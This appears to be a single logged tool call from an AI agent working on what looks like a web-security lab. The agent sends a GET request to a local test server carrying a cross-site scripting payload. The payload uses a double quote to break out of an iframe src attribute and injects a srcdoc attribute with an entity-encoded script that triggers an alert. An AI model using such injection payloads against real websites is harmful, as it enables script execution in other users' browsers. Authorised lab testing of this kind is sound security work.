# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, payload uses double-quote to break out of src attribute and add srcdoc with HTML entities to execute script in iframe","directly_call_identifier":"srcdoc_xss_breakout","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"url=\" srcdoc=\"\u0026lt;script\u0026gt;alert('XSS')\u0026lt;/script\u0026gt;","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32832/page"}}
```

